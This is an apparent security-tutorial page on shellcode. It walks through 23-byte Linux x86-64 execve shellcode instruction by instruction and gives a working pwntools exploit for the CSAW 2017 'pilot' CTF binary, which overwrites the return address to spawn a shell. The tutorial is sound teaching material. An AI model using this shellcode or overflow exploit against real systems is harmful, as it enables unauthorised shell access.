---
title: Shellcode
description: Raw machine code injected into a running process to hijack execution.
sidebar:
  order: 3
---

Shellcode is the payload. A stack overflow gives you control of the instruction pointer — shellcode is *what you point it at*. It's raw machine code, written directly in bytes, that does exactly one thing: give the attacker a shell.

## Why "shellcode"

The name comes from the historical goal: call `execve("/bin/sh", NULL, NULL)` to spawn a shell. With a shell, the attacker has interactive command-line access to the target system. Modern shellcode does far more — reverse shells, file exfiltration, privilege escalation — but the name stuck.

## Why it works

Connect this to the [stack buffer overflow](/security/stack-overflow/). If you can:

1. Inject data into a known memory location (your shellcode)
2. Overwrite the return address to point to that location

...then when the function returns, the CPU jumps to your shellcode and executes it as native instructions. The CPU doesn't know the difference between "legitimate code" and "attacker-injected bytes." It just executes whatever `RIP` points to.

## Anatomy of execve shellcode

Here's 23 bytes that spawn a shell on Linux x86-64:

```asm
xor rsi, rsi                          ; rsi = 0 (argv = NULL)
push rsi                              ; push null terminator onto stack
mov rdi, 0x68732f2f6e69622f           ; "/bin//sh" packed into 8 bytes
push rdi                              ; push the string onto the stack
push rsp                              ; push address of the string
pop rdi                               ; rdi = pointer to "/bin//sh"
push 59                               ; 59 = __NR_execve
pop rax                               ; rax = syscall number
cdq                                   ; rdx = 0 (envp = NULL)
syscall                               ; execve("/bin//sh", NULL, NULL)
```

Every instruction earns its place:

**`xor rsi, rsi` instead of `mov rsi, 0`** — `mov rsi, 0` encodes as `48 c7 c6 00 00 00 00` — four null bytes. If the shellcode passes through `strcpy`, `gets`, or any string function, a `\x00` terminates the copy early. `xor rsi, rsi` encodes as `48 31 f6` — no null bytes. This constraint shapes all shellcode: you must avoid bytes that break the injection vector.

**`"/bin//sh"` with double slash** — The string needs to be exactly 8 bytes to fit in a single register. `/bin/sh` is only 7 bytes. The extra `/` is ignored by the kernel — `//` is treated as `/` in Unix paths.

**`push 59; pop rax` instead of `mov rax, 59`** — Same reason as above: `mov rax, 59` produces null bytes in the encoding. `push 59; pop rax` achieves the same result without them.

**`cdq`** — Sign-extends `eax` into `edx`. Since `eax` is 59 (positive), `edx` becomes 0. One byte to zero a register.

:::danger[23 bytes is all it takes]
That's the entire payload. 23 bytes of machine code, and you have a shell. The difficulty isn't the shellcode — it's getting the CPU to execute it.
:::

## The exploitation flow

```
1. Find the buffer address (leaked by the program, or known)
2. Write shellcode into the buffer
3. Overflow past the buffer into the saved return address
4. Set return address = buffer address
5. Function returns → CPU jumps to buffer → executes shellcode
6. execve() replaces the process image with /bin/sh
7. Attacker has a shell
```

In memory:

```
Before overflow:                After overflow:
┌──────────────────┐            ┌──────────────────┐
│ return address   │            │ 0x7ffc...buffer  │ ← points to shellcode
├──────────────────┤            ├──────────────────┤
│ saved rbp        │            │ AAAAAAAAAAAAAAAA │ ← padding
├──────────────────┤            ├──────────────────┤
│                  │            │ shellcode bytes  │ ← xor rsi,rsi; push...
│ buffer[64]       │            │                  │
└──────────────────┘            └──────────────────┘
```

## Real CTF: CSAW 2017 pilot

The binary does two useful things for the attacker:

1. Prints the buffer address: `[*]Location: 0x7ffc12345678`
2. Reads user input into a stack buffer with no bounds check

The exploit:

```python
from pwn import *

target = process('./pilot')

# Read the leaked buffer address
target.recvuntil("[*]Location:")
leak = target.recvline()
buf_addr = int(leak.strip(b"\n"), 16)

# 23-byte execve shellcode
shellcode  = b"\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e"
shellcode += b"\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58"
shellcode += b"\x99\x0f\x05"

# Shellcode + padding to fill buffer + overwrite return address
payload = shellcode + b"0" * (0x28 - len(shellcode)) + p64(buf_addr)

target.send(payload)
target.interactive()  # interact with the spawned shell
```

What happens step by step:

1. `shellcode` (23 bytes) lands at the start of the buffer
2. `b"0" * (0x28 - len(shellcode))` pads to reach the return address (buffer is `0x28` = 40 bytes from return address)
3. `p64(buf_addr)` overwrites the return address with the buffer's address
4. When the function returns, execution jumps to the shellcode
5. `execve("/bin//sh", NULL, NULL)` runs — shell spawned

:::caution[This only works with no protections]
Compiled with `-fno-stack-protector -z execstack -no-pie`, all defenses are off. Real binaries have NX (stack not executable), ASLR (addresses randomized), and canaries. See [Binary Protections](/security/binary-protections/).
:::

## Why this matters

Shellcode is where everything converges:

- **Assembly** — you're writing raw instructions
- **The stack** — you're exploiting its layout
- **Memory** — you need to know where your code lives
- **Syscalls** — you're talking directly to the kernel
- **Binary encoding** — every byte matters, null bytes kill you

If you understand shellcode end-to-end, you understand how the machine executes code at the lowest level. The CPU doesn't have opinions about whose code it runs. It fetches, decodes, executes. That's it.

## Experiment

```bash
# Write the shellcode to a file and examine the bytes
echo -ne '\x48\x31\xf6\x56\x48\xbf\x2f\x62\x69\x6e' > sc.bin
echo -ne '\x2f\x2f\x73\x68\x57\x54\x5f\x6a\x3b\x58' >> sc.bin
echo -ne '\x99\x0f\x05' >> sc.bin

# Disassemble it
objdump -D -b binary -m i386:x86-64 sc.bin

# Check for null bytes (there should be none)
xxd sc.bin | grep ' 00'

# Count the bytes
wc -c sc.bin   # should be 23
```

:::tip[Build your own]
Write shellcode that does something simpler first — like `exit(42)`. That's just `mov rax, 60; mov rdi, 42; syscall`. Get it working, then build up to execve.
:::

## Connections

- **[Stack Buffer Overflow](/security/stack-overflow/)** — the vulnerability that gives you control of RIP
- **[Binary Protections](/security/binary-protections/)** — NX/DEP was invented specifically to stop shellcode execution on the stack
- **[Reverse Engineering](/security/reverse-engineering/)** — reading shellcode IS reading assembly
- **[Secure Coding](/security/secure-coding/)** — writing code that never gives attackers a place to inject
